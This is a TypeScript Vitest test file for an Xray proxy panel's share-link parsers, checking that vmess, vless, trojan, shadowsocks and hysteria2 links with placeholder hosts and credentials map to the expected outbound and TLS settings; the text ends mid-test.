import { describe, expect, it } from 'vitest';

import {
  parseOutboundLink,
  parseShadowsocksLink,
  parseTrojanLink,
  parseVlessLink,
  parseVmessLink,
  parseHysteria2Link,
  parseWireguardLink,
} from '@/lib/xray/outbound-link-parser';
import { formValuesToWirePayload, rawOutboundToFormValues } from '@/lib/xray/outbound-form-adapter';
import {
  ExternalShareLinkValueSchema,
  ExternalSubscriptionValueSchema,
} from '@/schemas/external-link';
import { Base64 } from '@/utils';

// Focused acceptance tests for the share-link parsers — one happy-path
// case per protocol family, plus a few common edge cases. The parsers
// produce wire-shape outbound rows; the modal hands them to
// rawOutboundToFormValues to seed Form.useForm.

describe('parseVmessLink', () => {
  it('parses a vmess:// link with ws + tls', () => {
    const json = {
      v: '2',
      ps: 'imported-vmess',
      add: '1.2.3.4',
      port: 8443,
      id: '11111111-2222-4333-8444-555555555555',
      aid: 0,
      scy: 'auto',
      net: 'ws',
      host: 'example.com',
      path: '/ws',
      tls: 'tls',
      sni: 'example.com',
      fp: 'chrome',
      alpn: 'h2,http/1.1',
    };
    const link = `vmess://${Base64.encode(JSON.stringify(json))}`;
    const out = parseVmessLink(link);
    expect(out).not.toBeNull();
    expect(out?.protocol).toBe('vmess');
    expect(out?.tag).toBe('imported-vmess');
    const settings = out?.settings as {
      vnext: Array<{
        address: string;
        port: number;
        users: Array<{ id: string; security: string }>;
      }>;
    };
    expect(settings.vnext[0].address).toBe('1.2.3.4');
    expect(settings.vnext[0].port).toBe(8443);
    expect(settings.vnext[0].users[0].id).toBe('11111111-2222-4333-8444-555555555555');
    const stream = out?.streamSettings as Record<string, unknown>;
    expect(stream.network).toBe('ws');
    expect(stream.security).toBe('tls');
    expect((stream.wsSettings as Record<string, unknown>).path).toBe('/ws');
    expect((stream.tlsSettings as Record<string, unknown>).serverName).toBe('example.com');
    expect((stream.tlsSettings as Record<string, unknown>).alpn).toEqual(['h2', 'http/1.1']);
  });

  // The exporter writes ech/vcn/pcs into the vmess object, so the importer has
  // to read them instead of leaving the tls checks it seeded empty.
  it('keeps the ech, vcn and pcs certificate checks', () => {
    const json = {
      v: '2',
      ps: 'pinned-vmess',
      add: '1.2.3.4',
      port: 8443,
      id: '11111111-2222-4333-8444-555555555555',
      scy: 'auto',
      net: 'tcp',
      tls: 'tls',
      sni: 'vmess.example.com',
      fp: 'chrome',
      ech: 'AEX+DQBB',
      vcn: 'vcn.example.com',
      pcs: 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=',
      cs: 'TLS_AES_128_GCM_SHA256:TLS_CHACHA20_POLY1305_SHA256',
    };
    const link = `vmess://${Base64.encode(JSON.stringify(json))}`;
    const out = parseVmessLink(link);
    expect(out).not.toBeNull();
    const stream = out?.streamSettings as Record<string, unknown>;
    const tls = stream.tlsSettings as Record<string, unknown>;
    expect(tls.echConfigList).toBe('AEX+DQBB');
    expect(tls.cipherSuites).toBe('TLS_AES_128_GCM_SHA256:TLS_CHACHA20_POLY1305_SHA256');
    expect(tls.verifyPeerCertByName).toBe('vcn.example.com');
    expect(tls.pinnedPeerCertSha256).toBe('AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=');
  });

  it('returns null for non-vmess links', () => {
    expect(parseVmessLink('vless://x@y:1')).toBeNull();
  });

  it('returns null for malformed base64', () => {
    expect(parseVmessLink('vmess://!!!not-base64!!!')).toBeNull();
  });
});

describe('parseVmessLink — XHTTP advanced fields', () => {
  it('round-trips xhttp knobs from the vmess JSON', () => {
    const json = {
      v: '2',
      ps: 'imported-xhttp',
      add: '1.2.3.4',
      port: 443,
      id: '11111111-2222-4333-8444-555555555555',
      aid: 0,
      scy: 'auto',
      net: 'xhttp',
      host: 'edge.example',
      path: '/sp',
      mode: 'stream-up',
      xPaddingBytes: '500-1500',
      scMaxEachPostBytes: '2000000',
      scMinPostsIntervalMs: '60',
      uplinkChunkSize: 8192,
      noGRPCHeader: true,
      tls: 'tls',
      sni: 'edge.example',
    };
    const link = `vmess://${Base64.encode(JSON.stringify(json))}`;
    const out = parseVmessLink(link);
    const stream = out?.streamSettings as Record<string, unknown>;
    const xhttp = stream.xhttpSettings as Record<string, unknown>;
    expect(xhttp.host).toBe('edge.example');
    expect(xhttp.path).toBe('/sp');
    expect(xhttp.mode).toBe('stream-up');
    expect(xhttp.xPaddingBytes).toBe('500-1500');
    expect(xhttp.scMaxEachPostBytes).toBe('2000000');
    expect(xhttp.scMinPostsIntervalMs).toBe('60');
    expect(xhttp.uplinkChunkSize).toBe(8192);
    expect(xhttp.noGRPCHeader).toBe(true);
  });

  it('round-trips xhttp padding-obfs knobs from the vmess JSON', () => {
    const json = {
      v: '2',
      ps: 'imported-pad',
      add: '1.2.3.4',
      port: 443,
      id: '11111111-2222-4333-8444-555555555555',
      aid: 0,
      scy: 'auto',
      net: 'xhttp',
      host: 'edge.example',
      path: '/sp',
      xPaddingObfsMode: true,
      xPaddingKey: 'secret-key',
      xPaddingHeader: 'X-Pad',
      xPaddingPlacement: 'header',
      xPaddingMethod: 'random',
      sessionKey: 'X-Session',
      seqKey: 'X-Seq',
      noSSEHeader: true,
      scMaxBufferedPosts: 50,
      tls: 'tls',
    };
    // legacy sessionKey must alias onto the renamed sessionIDKey (#6258)
    const link = `vmess://${Base64.encode(JSON.stringify(json))}`;
    const out = parseVmessLink(link);
    const xhttp = (out!.streamSettings as Record<string, unknown>).xhttpSettings as Record<
      string,
      unknown
    >;
    expect(xhttp.xPaddingObfsMode).toBe(true);
    expect(xhttp.xPaddingKey).toBe('secret-key');
    expect(xhttp.xPaddingHeader).toBe('X-Pad');
    expect(xhttp.xPaddingPlacement).toBe('header');
    expect(xhttp.xPaddingMethod).toBe('random');
    expect(xhttp.sessionIDKey).toBe('X-Session');
    expect(xhttp.sessionKey).toBeUndefined();
    expect(xhttp.seqKey).toBe('X-Seq');
    expect(xhttp.noSSEHeader).toBe(true);
    expect(xhttp.scMaxBufferedPosts).toBe(50);
  });
});

describe('parseVlessLink — XHTTP advanced fields', () => {
  it('round-trips xhttp knobs from URL query params', () => {
    const link =
      'vless://uuid@srv.example:443' +
      '?type=xhttp&security=tls&host=edge.example&path=%2Fsp&mode=stream-up' +
      '&xPaddingBytes=500-1500&scMaxEachPostBytes=2000000' +
      '&scMinPostsIntervalMs=60&uplinkChunkSize=8192&noGRPCHeader=true' +
      '#imported-xhttp';
    const out = parseVlessLink(link);
    const stream = out?.streamSettings as Record<string, unknown>;
    const xhttp = stream.xhttpSettings as Record<string, unknown>;
    expect(xhttp.host).toBe('edge.example');
    expect(xhttp.path).toBe('/sp');
    expect(xhttp.mode).toBe('stream-up');
    expect(xhttp.xPaddingBytes).toBe('500-1500');
    expect(xhttp.scMaxEachPostBytes).toBe('2000000');
    expect(xhttp.scMinPostsIntervalMs).toBe('60');
    expect(xhttp.uplinkChunkSize).toBe(8192);
    expect(xhttp.noGRPCHeader).toBe(true);
  });

  it('round-trips xhttp padding-obfs knobs from URL query params', () => {
    const link =
      'vless://uuid@srv.example:443' +
      '?type=xhttp&security=tls&host=edge.example&path=%2Fsp' +
      '&xPaddingObfsMode=true&xPaddingKey=secret-key&xPaddingHeader=X-Pad' +
      '&xPaddingPlacement=header&xPaddingMethod=random' +
      '&sessionIDKey=X-Session&sessionIDTable=Base62&sessionIDLength=16-32' +
      '&seqKey=X-Seq&noSSEHeader=true' +
      '&scMaxBufferedPosts=50' +
      '#imported-pad';
    const out = parseVlessLink(link);
    const xhttp = (out!.streamSettings as Record<string, unknown>).xhttpSettings as Record<
      string,
      unknown
    >;
    expect(xhttp.xPaddingObfsMode).toBe(true);
    expect(xhttp.xPaddingKey).toBe('secret-key');
    expect(xhttp.xPaddingHeader).toBe('X-Pad');
    expect(xhttp.xPaddingPlacement).toBe('header');
    expect(xhttp.xPaddingMethod).toBe('random');
    expect(xhttp.sessionIDKey).toBe('X-Session');
    expect(xhttp.sessionIDTable).toBe('Base62');
    expect(xhttp.sessionIDLength).toBe('16-32');
    expect(xhttp.seqKey).toBe('X-Seq');
    expect(xhttp.noSSEHeader).toBe(true);
    expect(xhttp.scMaxBufferedPosts).toBe(50);
  });
});

describe('parseVlessLink', () => {
  // Older panels share xdns as string lists (pre-26.9.30, a load error) or as name/typed
  // resolver objects (26.9.30) that xray-core 26.10.10 reads as no domain at all.
  it.each([
    ['pre-26.9.30 string lists', { resolvers: ['t.example.com+udp://8.8.8.8:53'] }],
    [
      '26.9.30 objects',
      {
        domains: [{ name: 't.example.com', types: [16], edns0: 1232 }],
        resolvers: [{ type: 'udp', settings: { addr: '8.8.8.8:53' } }],
      },
    ],
  ])('upgrades a %s xdns fm= mask to names/addrs', (_shape, settings) => {
    const fm = encodeURIComponent(JSON.stringify({ udp: [{ type: 'xdns', settings }] }));
    const out = parseVlessLink(
      `vless://11111111-2222-4333-8444-555555555555@srv:53?type=kcp&security=none&fm=${fm}#dns`,
    );
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as {
      udp: Array<{ settings: unknown }>;
    };
    expect(finalmask.udp[0].settings).toEqual({
      domains: [{ names: ['t.example.com'], types: [16], edns0: 1232 }],
      resolvers: [{ addrs: ['udp://8.8.8.8:53'] }],
    });
  });

  it('parses a vless:// link with reality', () => {
    const link =
      'vless://11111111-2222-4333-8444-555555555555@srv.example:443' +
      '?type=tcp&security=reality&pbk=pubkey&sid=abcd&fp=chrome&sni=cloudflare.com&flow=xtls-rprx-vision' +
      '&support-x25519mlkem768=true' +
      '#imported-vless';
    const out = parseVlessLink(link);
    expect(out?.protocol).toBe('vless');
    expect(out?.tag).toBe('imported-vless');
    const settings = out?.settings as { id: string; flow: string; address: string; port: number };
    expect(settings.id).toBe('11111111-2222-4333-8444-555555555555');
    expect(settings.address).toBe('srv.example');
    expect(settings.port).toBe(443);
    expect(settings.flow).toBe('xtls-rprx-vision');
    const stream = out?.streamSettings as Record<string, unknown>;
    expect(stream.security).toBe('reality');
    const reality = stream.realitySettings as Record<string, unknown>;
    expect(reality.publicKey).toBe('pubkey');
    expect(reality.shortId).toBe('abcd');
    expect(reality.serverName).toBe('cloudflare.com');
    // The hint is for Mihomo; xray-core's REALITYConfig has no such field.
    expect(reality).not.toHaveProperty('supportX25519Mlkem768');

    const form = rawOutboundToFormValues(out!);
    const saved = formValuesToWirePayload(form);
    const savedReality = (saved.streamSettings as Record<string, unknown>)
      .realitySettings as Record<string, unknown>;
    expect(savedReality).not.toHaveProperty('supportX25519Mlkem768');
  });

  it('parses encryption + pqv (post-quantum) into settings and mldsa65Verify', () => {
    const enc = 'mlkem768x25519plus.native.0rtt.G3cdPSd1-NnlpTbWNSM5vHsT5VNzWfFzYSKwbUMnV1Y';
    const pqv = 'GIsemxbGPjDRH1ONfmoGlVkJ4etNuLmYDvzpjmFFreDLd8WjoJxJ4Fmt_NQJaC6';
    const link =
      'vless://9406c224-8ac6-4675-ae0b-f93785959418@localhost:1121' +
      `?encryption=${enc}&pqv=${pqv}` +
      '&security=reality&sid=29cf418813d5bac7&sni=aws.amazon.com' +
      '&pbk=aQaGBOT2hMfXWebYtjADoOVUrP8qZRdwXVap7nrId0I&fp=chrome&spx=%2FOUTjB7xHRiP4zBP&type=tcp' +
      '#giqssbgmo9';
    const out = parseVlessLink(link);
    const settings = out?.settings as { encryption: string };
    expect(settings.encryption).toBe(enc);
    const reality = (out!.streamSettings as Record<string, unknown>).realitySettings as Record<
      string,
      unknown
    >;
    expect(reality.mldsa65Verify).toBe(pqv);
    expect(reality.publicKey).toBe('aQaGBOT2hMfXWebYtjADoOVUrP8qZRdwXVap7nrId0I');
  });
});

describe('mKCP share params', () => {
  // The emitter flattens one mkcp-legacy mask per field into headerType/seed; a merged
  // mask drops the seed in xray-core (MkcpLegacy.Build), so import rebuilds them separately.
  type Mask = { type: string; settings: { header: string; value: string } };
  const vmessKcp = (fields: Record<string, unknown>) =>
    'vmess://' +
    Base64.encode(
      JSON.stringify({
        v: '2',
        add: 'h.com',
        port: 443,
        id: '11111111-2222-4333-8444-555555555555',
        net: 'kcp',
        tls: 'none',
        ...fields,
      }),
    );
  const parse = (link: string) => {
    const out = link.startsWith('trojan://')
      ? parseTrojanLink(link)
      : link.startsWith('vmess://')
        ? parseVmessLink(link)
        : parseVlessLink(link);
    expect(out).not.toBeNull();
    const stream = out!.streamSettings as Record<string, unknown>;
    const kcp = stream.kcpSettings as { mtu: number; tti: number };
    const udp = (stream.finalmask as { udp?: Mask[] } | undefined)?.udp ?? [];
    return {
      kcp: { mtu: kcp.mtu, tti: kcp.tti },
      masks: udp.map((m) => [m.type, m.settings.header, m.settings.value]),
    };
  };

  it.each([
    [
      'vless header and seed become two masks, seed first',
      'vless://11111111-2222-4333-8444-555555555555@h.com:443?type=kcp&headerType=wechat-video&seed=secret-seed&mtu=1400&tti=50&security=none#kcp1',
      { mtu: 1400, tti: 50 },
      [
        ['mkcp-legacy', '', 'secret-seed'],
        ['mkcp-legacy', 'wechat', ''],
      ],
    ],
    [
      'trojan header only adds no seed mask',
      'trojan://pw@h.com:443?type=kcp&headerType=srtp&security=none#kcp-tj',
      { mtu: 1350, tti: 20 },
      [['mkcp-legacy', 'srtp', '']],
    ],
    [
      'seed only adds no header mask',
      'vless://uuid@h.com:443?type=kcp&headerType=none&seed=abc123&security=none',
      { mtu: 1350, tti: 20 },
      [['mkcp-legacy', '', 'abc123']],
    ],
    [
      'mtu/tti outside KCPConfig.Build bounds keep the defaults',
      'vless://uuid@h.com:443?type=kcp&mtu=10&tti=5000&security=none',
      { mtu: 1350, tti: 20 },
      [],
    ],
    [
      'non-decimal mtu keeps the default like the Go importer',
      'vless://uuid@h.com:443?type=kcp&mtu=1.5&tti=1e2&security=none',
      { mtu: 1350, tti: 20 },
      [],
    ],
    [
      'a prototype key is not a header type',
      'vless://uuid@h.com:443?type=kcp&headerType=constructor&seed=abc&security=none',
      { mtu: 1350, tti: 20 },
      [],
    ],
    [
      'vmess header and seed from type and path',
      vmessKcp({ type: 'wechat-video', path: 'secret-seed', mtu: 1400, tti: 50 }),
      { mtu: 1400, tti: 50 },
      [
        ['mkcp-legacy', '', 'secret-seed'],
        ['mkcp-legacy', 'wechat', ''],
      ],
    ],
    [
      'vmess fm mkcp-legacy mask wins over path',
      vmessKcp({
        type: 'none',
        path: 's3cr3tSeed',
        mtu: 1350,
        tti: 20,
        fm: JSON.stringify({
          udp: [{ settings: { header: '', value: 's3cr3tSeed' }, type: 'mkcp-legacy' }],
        }),
      }),
      { mtu: 1350, tti: 20 },
      [['mkcp-legacy', '', 's3cr3tSeed']],
    ],
  ])('%s', (_name, link, kcp, masks) => {
    expect(parse(link)).toEqual({ kcp, masks });
  });

  it('keeps a vmess fm udp mask', () => {
    const fm = JSON.stringify({
      udp: [{ type: 'salamander', settings: { password: 'obfspw123' } }],
    });
    const out = parseVmessLink(vmessKcp({ type: 'none', fm }));
    expect((out!.streamSettings as Record<string, unknown>).finalmask).toEqual({
      udp: [{ type: 'salamander', settings: { password: 'obfspw123' } }],
    });
  });
});

describe('parseTrojanLink', () => {
  it('parses a trojan:// link with ws + tls', () => {
    const link =
      'trojan://secret-pw@srv.example:8443?type=ws&security=tls&host=example.com&path=/tj&sni=example.com#imported-trojan';
    const out = parseTrojanLink(link);
    expect(out?.protocol).toBe('trojan');
    const settings = out?.settings as {
      servers: Array<{ address: string; port: number; password: string }>;
    };
    expect(settings.servers[0].address).toBe('srv.example');
    expect(settings.servers[0].port).toBe(8443);
    expect(settings.servers[0].password).toBe('secret-pw');
    const stream = out?.streamSettings as Record<string, unknown>;
    expect(stream.network).toBe('ws');
    expect((stream.wsSettings as Record<string, unknown>).path).toBe('/tj');
  });

  it('reads the cs cipher suites into tlsSettings, as the Go link parser does', () => {
    const out = parseTrojanLink(
      'trojan://pw@srv.example:443?type=tcp&security=tls&sni=srv.example&fp=unsafe&cs=TLS_AES_256_GCM_SHA384#cs',
    );
    const stream = out!.streamSettings as Record<string, unknown>;
    const tls = stream.tlsSettings as Record<string, unknown>;
    expect(tls.cipherSuites).toBe('TLS_AES_256_GCM_SHA384');
  });
});

describe('parseShadowsocksLink', () => {
  it('parses the modern userinfo@host:port form', () => {
    // ss://base64(method:password)@host:port#remark
    const userinfo = Base64.encode('2022-blake3-aes-128-gcm:supersecret');
    const link = `ss://${userinfo}@1.2.3.4:8388#imported-ss`;
    const out = parseShadowsocksLink(link);
    expect(out?.protocol).toBe('shadowsocks');
    expect(out?.tag).toBe('imported-ss');
    const settings = out?.settings as {
      servers: Array<{ address: string; port: number; method: string; password: string }>;
    };
    expect(settings.servers[0].address).toBe('1.2.3.4');
    expect(settings.servers[0].port).toBe(8388);
    expect(settings.servers[0].method).toBe('2022-blake3-aes-128-gcm');
    expect(settings.servers[0].password).toBe('supersecret');
  });

  it('keeps the port when the link carries a query string (2022 two-key password)', () => {
    const link =
      'ss://MjAyMi1ibGFrZTMtYWVzLTI1Ni1nY206LzhsdFZKaU90azE2QmhKZG9WZVRmSkNNUEJlRGhjcmkycTN0dzU1OUZvYz06YUhuTTB6ZnpFaTdRejc5dzlxNWFFWWVQVnpDU0wxaHV4RnZXZFB6OFZHST0@localhost:30757?type=tcp#pahf4urt53';
    const out = parseShadowsocksLink(link);
    expect(out?.protocol).toBe('shadowsocks');
    expect(out?.tag).toBe('pahf4urt53');
    const settings = out?.settings as {
      servers: Array<{ address: string; port: number; method: string; password: string }>;
    };
    expect(settings.servers[0].address).toBe('localhost');
    expect(settings.servers[0].port).toBe(30757);
    expect(settings.servers[0].method).toBe('2022-blake3-aes-256-gcm');
    expect(settings.servers[0].password).toBe(
      '/8ltVJiOtk16BhJdoVeTfJCMPBeDhcri2q3tw559Foc=:aHnM0zfzEi7Qz79w9q5aEYePVzCSL1huxFvWdPz8VGI=',
    );
  });

  it('parses the legacy base64-of-whole form', () => {
    // ss://base64(method:password@host:port)#remark
    const inner = Base64.encode('aes-256-gcm:legacypw@10.0.0.1:1080');
    const link = `ss://${inner}#imported-legacy`;
    const out = parseShadowsocksLink(link);
    const settings = out?.settings as {
      servers: Array<{ address: string; port: number; method: string; password: string }>;
    };
    expect(settings.servers[0].address).toBe('10.0.0.1');
    expect(settings.servers[0].port).toBe(1080);
    expect(settings.servers[0].method).toBe('aes-256-gcm');
    expect(settings.servers[0].password).toBe('legacypw');
  });

  it('preserves Xray TLS query params on import (round-trip)', () => {
    const userinfo = Base64.encode('chacha20-ietf-poly1305:secretpass', true);
    const link =
      `ss://${userinfo}@example.com:443` +
      '?alpn=h2%2Chttp%2F1.1&fp=firefox&security=tls&sni=example.com&type=tcp#user';
    const out = parseShadowsocksLink(link);
    expect(out?.protocol).toBe('shadowsocks');
    expect(out?.tag).toBe('user');
    const settings = out?.settings as {
      servers: Array<{ address: string; port: number; method: string; password: string }>;
    };
    expect(settings.servers[0]).toMatchObject({
      address: 'example.com',
      port: 443,
      method: 'chacha20-ietf-poly1305',
      password: 'secretpass',
    });
    const stream = out?.streamSettings as Record<string, unknown>;
    expect(stream.network).toBe('tcp');
    expect(stream.security).toBe('tls');
    const tls = stream.tlsSettings as Record<string, unknown>;
    expect(tls.serverName).toBe('example.com');
    expect(tls.fingerprint).toBe('firefox');
    expect(tls.alpn).toEqual(['h2', 'http/1.1']);
  });

  // The panel exports tcp/http obfuscation as the SIP002 plugin only, so the
  // importer has to rebuild the header it stands for.
  it('rebuilds the tcp/http header from the obfs-local plugin', () => {
    const userinfo = Base64.encode('aes-256-gcm:secretpass', true);
    const plugin = encodeURIComponent('obfs-local;obfs=http;obfs-host=obfs.example.com');
    const link = `ss://${userinfo}@example.com:8388?plugin=${plugin}#user`;
    const stream = parseShadowsocksLink(link)?.streamSettings as Record<string, unknown>;
    expect((stream.tcpSettings as Record<string, unknown>).header).toMatchObject({
      type: 'http',
      request: { headers: { Host: ['obfs.example.com'] } },
    });
  });

  it('leaves a plugin without an xray header alone', () => {
    const userinfo = Base64.encode('aes-256-gcm:secretpass', true);
    const plugin = encodeURIComponent('obfs-local;obfs=tls');
    const link = `ss://${userinfo}@example.com:8388?plugin=${plugin}#user`;
    const stream = parseShadowsocksLink(link)?.streamSettings as Record<string, unknown>;
    expect((stream.tcpSettings as Record<string, unknown>).header).toMatchObject({ type: 'none' });
  });

  it('decodes URL-safe base64 userinfo (as the emitter writes it)', () => {
    const method = 'aes-256-gcm';
    const password = '>>>';
    const userinfo = Base64.encode(`${method}:${password}`, true);
    expect(userinfo).toMatch(/[-_]/);
    const out = parseShadowsocksLink(`ss://${userinfo}@1.2.3.4:8388#urlsafe`);
    const settings = out?.settings as { servers: Array<{ method: string; password: string }> };
    expect(settings.servers[0].method).toBe(method);
    expect(settings.servers[0].password).toBe(password);
  });

  // Same endpoint rules as the server's parser (internal/util/link), which refuses what this accepted.
  const ssForms: Record<string, (userInfo: string, hostPort: string) => string> = {
    modern: (userInfo, hostPort) => `ss://${Base64.encode(userInfo, true)}@${hostPort}#node`,
    'modern plain': (userInfo, hostPort) => `ss://${userInfo}@${hostPort}#node`,
    legacy: (userInfo, hostPort) => `ss://${Base64.encode(`${userInfo}@${hostPort}`)}#node`,
  };
  const ssServer = (link: string) =>
    (
      parseShadowsocksLink(link)?.settings as
        | { servers: Array<Record<string, unknown>> }
        | undefined
    )?.servers[0];

  it.each(Object.keys(ssForms))(
    '%s: reads an "@" password and an unbracketed IPv6 host',
    (form) => {
      expect(ssServer(ssForms[form]('aes-256-gcm:p@ss', '[2001:db8::1]:8388'))).toMatchObject({
        address: '2001:db8::1',
        port: 8388,
        password: 'p@ss',
      });
    },
  );

  it.each(Object.keys(ssForms))('%s: refuses an endpoint the server parser refuses', (form) => {
    for (const hostPort of [
      '1.2.3.4:0',
      '1.2.3.4:65536',
      '1.2.3.4:-1',
      '1.2.3.4:notaport',
      ':8388',
      'example.com',
      'exa mple.com:8388',
      'exa%zzmple.com:8388',
      'example.com:8388/path',
      '[1.2.3.4]:8388',
      '[example.com]:8388',
      'exa%41mple.com:8388',
      'exa\\mple.com:8388',
    ]) {
      expect(parseShadowsocksLink(ssForms[form]('aes-256-gcm:pw', hostPort)), hostPort).toBeNull();
    }
  });

  it.each(Object.keys(ssForms))('%s: reads an escaped UTF-8 host and an IPv6 zone', (form) => {
    for (const [hostPort, address] of [
      ['%D0%BF%D1%80%D0%B8.%D1%80%D1%84:8388', 'при.рф'],
      ['[fe80::1%25eth0]:8388', 'fe80::1%eth0'],
    ]) {
      expect(ssServer(ssForms[form]('aes-256-gcm:pw', hostPort)), hostPort).toMatchObject({
        address,
        port: 8388,
      });
    }
  });

  // net/url takes these in a host too, so the panel must not be stricter than the server.
  it.each(Object.keys(ssForms))('%s: keeps the hosts net/url accepts', (form) => {
    for (const [hostPort, address] of [
      ['exa<mple.com:8388', 'exa<mple.com'],
      ['exa"mple.com:8388', 'exa"mple.com'],
      ['a%25b:8388', 'a%b'],
    ]) {
      expect(ssServer(ssForms[form]('aes-256-gcm:pw', hostPort)), hostPort).toMatchObject({
        address,
        port: 8388,
      });
    }
  });
});

describe('parseHysteria2Link', () => {
  // A panel older than the 26.9.9 core shares its hop range as quicParams.udpHop in fm=,
  // which the core ignores; the import must hand it the udphop mask instead.
  it('upgrades a legacy fm= quicParams.udpHop to the udphop mask', () => {
    const fm = encodeURIComponent(
      JSON.stringify({ quicParams: { udpHop: { ports: '20000-30000', interval: '5-10' } } }),
    );
    const out = parseHysteria2Link(
      `hysteria2://auth@hy.example.com:443?sni=hy.example.com&fm=${fm}#hy`,
    );
    expect((out!.streamSettings as Record<string, unknown>).finalmask).toEqual({
      udp: [
        {
          type: 'udphop',
          settings: { mode: 'intervalRemote', remotePorts: '20000-30000', interval: '5-10' },
        },
      ],
    });
  });

  // The core reverses the UDP masks and refuses a udphop anywhere but last ("incorrect index"),
  // so an import of a link that lists it first must reorder it like the Go importer does.
  it('moves a udphop mask listed first in fm= to the end', () => {
    const hop = {
      type: 'udphop',
      settings: { mode: 'intervalRemote', remotePorts: '20000-30000' },
    };
    const salamander = { type: 'salamander', settings: { password: 's3cr3t' } };
    const fm = encodeURIComponent(JSON.stringify({ udp: [hop, salamander] }));
    const out = parseHysteria2Link(
      `hysteria2://auth@hy.example.com:443?sni=hy.example.com&fm=${fm}#hy`,
    );
    expect((out!.streamSettings as Record<string, unknown>).finalmask).toEqual({
      udp: [salamander, hop],
    });
  });

  it('parses a hysteria2:// link with sni', () => {
    const link = 'hysteria2://auth-secret@srv.example:443?sni=example.com#imported-hy2';
    const out = parseHysteria2Link(link);
    expect(out?.protocol).toBe('hysteria');
    expect(out?.tag).toBe('imported-hy2');
    const settings = out?.settings as { address: string; port: number; version: number };
    expect(settings.address).toBe('srv.example');
    expect(settings.port).toBe(443);
    expect(settings.version).toBe(2);
    const stream = out?.streamSettings as Record<string, unknown>;
    const hys = stream.hysteriaSettings as Record<string, unknown>;
    expect(hys.auth).toBe('auth-secret');
    expect((stream.tlsSettings as Record<string, unknown>).serverName).toBe('example.com');
  });

  it.each([
    ['userpass auth', 'hysteria2://user:p%40ss@example.test:443/?sni=example.test#x', 'user:p@ss'],
    ['plain auth', 'hysteria2://p%40ss@example.test:443/?sni=example.test#x', 'p@ss'],
  ])('imports the decoded %s', (_name, link, want) => {
    const stream = parseHysteria2Link(link)?.streamSettings as Record<string, unknown>;
    expect((stream.hysteriaSettings as Record<string, unknown>).auth).toBe(want);
  });

  it('also accepts hy2:// alias', () => {
    const out = parseHysteria2Link('hy2://auth@srv:443?sni=example.com');
    expect(out?.protocol).toBe('hysteria');
  });

  it('parses alpn, fingerprint and the salamander UDP mask (fm) — #4760', () => {
    const link =
      'hysteria2://78e7795a209c4c099f896a816fc8448f@news.domain.org:8443?' +
      'alpn=h2%2Chttp%2F1.1&' +
      'fm=%7B%22udp%22%3A%5B%7B%22settings%22%3A%7B%22password%22%3A%22ftwfgb9655hh2mgo%22%7D%2C%22type%22%3A%22salamander%22%7D%5D%7D&' +
      'fp=chrome&obfs=salamander&obfs-password=655hh2mgo&security=tls&sni=news.domain.org' +
      '#hy2-ej596ty350qs';
    const out = parseHysteria2Link(link);
    expect(out).not.toBeNull();
    const stream = out!.streamSettings as Record<string, unknown>;
    const tls = stream.tlsSettings as Record<string, unknown>;
    expect(tls.alpn).toEqual(['h2', 'http/1.1']);
    expect(tls.fingerprint).toBe('chrome');
    expect(tls.serverName).toBe('news.domain.org');
    const finalmask = stream.finalmask as Record<string, unknown>;
    expect(finalmask).toBeDefined();
    const udp = finalmask.udp as Array<Record<string, unknown>>;
    expect(udp).toHaveLength(1);
    expect(udp[0].type).toBe('salamander');
    expect((udp[0].settings as Record<string, unknown>).password).toBe('ftwfgb9655hh2mgo');
  });

  it('reconstructs the salamander mask from standard obfs= without fm=', () => {
    const link =
      'hysteria2://auth@news.domain.org:8443?security=tls&sni=news.domain.org' +
      '&obfs=salamander&obfs-password=ftwfgb9655hh2mgo#hy2-std-obfs';
    const out = parseHysteria2Link(link);
    expect(out).not.toBeNull();
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as Record<
      string,
      unknown
    >;
    expect(finalmask).toBeDefined();
    const udp = finalmask.udp as Array<Record<string, unknown>>;
    expect(udp).toHaveLength(1);
    expect(udp[0].type).toBe('salamander');
    expect((udp[0].settings as Record<string, unknown>).password).toBe('ftwfgb9655hh2mgo');
  });

  it('adds no salamander mask when the link carries neither obfs nor fm', () => {
    const out = parseHysteria2Link('hysteria2://auth@srv:443?security=tls&sni=srv#hy2-plain');
    expect(out).not.toBeNull();
    expect((out!.streamSettings as Record<string, unknown>).finalmask).toBeUndefined();
  });

  it('ignores obfs=salamander when no obfs-password is present', () => {
    const out = parseHysteria2Link(
      'hysteria2://auth@srv:443?security=tls&obfs=salamander#hy2-nopw',
    );
    expect(out).not.toBeNull();
    expect((out!.streamSettings as Record<string, unknown>).finalmask).toBeUndefined();
  });

  it.each([
    ['obfs_password', 'obfs_password=aliaspw', 'aliaspw'],
    ['obfsPassword', 'obfsPassword=camelpw', 'camelpw'],
    ['case-insensitive type', 'obfs=Salamander&obfs-password=mixed', 'mixed'],
  ])('accepts the %s form of the obfs pair', (_name, query, want) => {
    const base = query.includes('obfs=') ? query : `obfs=salamander&${query}`;
    const out = parseHysteria2Link(`hysteria2://auth@srv:443?security=tls&${base}#hy2-alias`);
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as Record<
      string,
      unknown
    >;
    const udp = finalmask.udp as Array<Record<string, unknown>>;
    expect(udp).toHaveLength(1);
    expect(udp[0].type).toBe('salamander');
    expect((udp[0].settings as Record<string, unknown>).password).toBe(want);
  });

  it('appends the obfs salamander mask alongside a non-salamander fm mask', () => {
    const fm = encodeURIComponent(
      JSON.stringify({
        udp: [{ type: 'mkcp-legacy', settings: { header: 'srtp' } }],
      }),
    );
    const link = `hysteria2://auth@srv:443?security=tls&fm=${fm}&obfs=salamander&obfs-password=added#hy2-append`;
    const out = parseHysteria2Link(link);
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as Record<
      string,
      unknown
    >;
    const udp = finalmask.udp as Array<Record<string, unknown>>;
    expect(udp).toHaveLength(2);
    expect(udp[0].type).toBe('mkcp-legacy');
    expect(udp[1].type).toBe('salamander');
    expect((udp[1].settings as Record<string, unknown>).password).toBe('added');
  });

  it('fills the password of a password-less fm salamander mask from obfs', () => {
    const fm = encodeURIComponent(
      JSON.stringify({
        udp: [{ type: 'salamander', settings: {} }],
      }),
    );
    const link = `hysteria2://auth@srv:443?security=tls&fm=${fm}&obfs=salamander&obfs-password=fromobfs#hy2-fill`;
    const out = parseHysteria2Link(link);
    const finalmask = (out!.streamSettings as Record<string, unknown>).finalmask as Record<
      string,
      unknown
    >;
